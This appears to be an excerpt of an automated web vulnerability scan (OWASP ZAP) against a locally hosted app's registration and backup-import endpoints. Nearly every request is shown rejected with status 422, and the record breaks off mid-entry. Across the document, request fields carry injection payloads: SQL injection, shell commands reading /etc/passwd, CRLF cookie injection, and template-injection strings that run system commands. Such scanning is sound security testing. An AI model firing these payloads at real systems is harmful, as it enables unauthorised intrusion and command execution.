* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe OR 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe&cat /etc/passwd&")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe&type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe' AND '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe' AND '1'='2' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe' OR '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe' UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe'&cat /etc/passwd&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe'&type %SYSTEMROOT%\\win.ini&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe') UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe';cat /etc/passwd;'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe';get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe'|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe) UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe;cat /etc/passwd;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe;get-help #")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe;get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe\" UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe\"&cat /etc/passwd&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe\"&type %SYSTEMROOT%\\win.ini&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe\";cat /etc/passwd;\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe\";get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe\"|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("John Doe|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("LxTlSdYVHqTmPJfMMbmpvRkXELqjgYpVBbnNRaaLZCRHoTNEImbwdijnHZGngRIpiHGNIsSnvOfwjHcVTxmrkEqKwuHglYfjZZCpNTVFtrNOoLGtPZCNasjkabWTQcNgJQSAvVhKWJhXZqKTQVqQugIjBCblCiNHVPPADVEkiwekpMtATssIXoiRbNSJUWBCbjXiBLBKRJhhMFIYuRYmdCfrpumatuCEPXcsDyUnTNiKTARbkUFmYHEJvlabWswwJZSHOKIQPElUCKeJIHUqJLYvUZFtmHUBktXxwhpMiwCWynhQREpNtBYhgFZCMGpgsEFqORoXWmAxGRyQshqOwmhwppKOKIvqApTvplRIKjMcMZHZaEWUHyFygLdnfbZwMVrONBiCiaPRvLNZgngpPbEBHaJjQifmHHhekCptTbPcLUsNoyPppcaOCjLPiSOUZuNpihGDhiQsnILdcYOkkMEIZrphkZRjaQfTwOHBupiaXGBVMDlfmVBAmEqtXFm)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("Set-cookie: Tamper=9a806cb4-e82f-473b-807c-cbe27f894bcd")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("URL='http://8225419074784479462.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("ZAP %1!s%2!s%3!s%4!s%5!s%6!s%7!s%8!s%9!s%10!s%11!s%12!s%13!s%14!s%15!s%16!s%17!s%18!s%19!s%20!s%21!n%22!n%23!n%24!n%25!n%26!n%27!n%28!n%29!n%30!n%31!n%32!n%33!n%34!n%35!n%36!n%37!n%38!n%39!n%40!n\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("ZAP%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("\"'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("\"+response.write(913,716*291,606)+\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("\"/><xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("\";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var=\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("\"><!--#EXEC cmd=\"dir \\\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("\"><!--#EXEC cmd=\"ls /\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("]]>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("any?\nSet-cookie: Tamper=9a806cb4-e82f-473b-807c-cbe27f894bcd")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("any?\r\nSet-cookie: Tamper=9a806cb4-e82f-473b-807c-cbe27f894bcd")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("any?\r\nSet-cookie: Tamper=9a806cb4-e82f-473b-807c-cbe27f894bcd\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("any\nSet-cookie: Tamper=9a806cb4-e82f-473b-807c-cbe27f894bcd")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("any\r\nSet-cookie: Tamper=9a806cb4-e82f-473b-807c-cbe27f894bcd")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("any\r\nSet-cookie: Tamper=9a806cb4-e82f-473b-807c-cbe27f894bcd\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("cat /etc/passwd")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("http://\\8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("http://www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("http://www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("http://www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("http://www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("http://www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("https://8225419074784479462%2eowasp%2eorg")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("https://8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("https://8225419074784479462.owasp.org/?John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("https://\\8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("response.write(913,716*291,606)")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("system-property('xsl:vendor')/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("zj 5171*8993 zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("zj#set($x=8148*8241)${x}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("zj#{8340*1264}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("zj${5975*3876}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("zj<%=9553*6543%>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("zj<p th:text=\"${9827*2676}\"></p>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("zj{#3901*8310}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("zj{2693*6428}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("zj{@7461*1936}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("zj{@math key=\"2833\" method=\"multiply\" operand=\"6537\"/}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("zj{{19020|add:16300}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("zj{{4274*9711}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("zj{{=8861*7485}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("zj{{print \"8711\" \"2740\"}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("{system(\"sleep 15\")}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("{{= global.process.mainModule.require('child_process').execSync('sleep 15').toString() }}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("{{\"\".__class__.__mro__[1].__subclasses__()[157].__repr__.__globals__.get(\"__builtins__\").get(\"__import__\")(\"subprocess\").check_output(\"sleep 15\")}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("{{__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register
  * Node Name: `http://host.docker.internal:3299/api/auth/register ()("{{range.constructor(\"return eval(\\\"global.process.mainModule.require('child_process').execSync('sleep 15').toString()\\\")\")()}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/register/
  * Node Name: `http://host.docker.internal:3299/api/auth/register/ ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("#set($engine=\"\")\n#set($proc=$engine.getClass().forName(\"java.lang.Runtime\").getRuntime().exec(\"sleep 15\"))\n#set($null=$proc.waitFor())\n${null}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("#{%x(sleep 15)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("#{global.process.mainModule.require('child_process').execSync('sleep 15').toString()}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}\\")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("${__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("';print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var='")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("+response.write({0}*{1})+")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("5;URL='https://8225419074784479462.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("5;URL='https://8225419074784479462.owasp.org/?John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()(";")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()(";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("<!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("<!--#EXEC cmd=\"dir \\\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("<!--#EXEC cmd=\"ls /\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("<")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("<#assign ex=\"freemarker.template.utility.Execute\"?new()> ${ ex(\"sleep 15\") }")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("<%= global.process.mainModule.require('child_process').execSync('sleep 15').toString()%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
  * Node Name: `http://host.docker.internal:3299/api/backup/import ()("<%=%x(sleep 15)%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/import
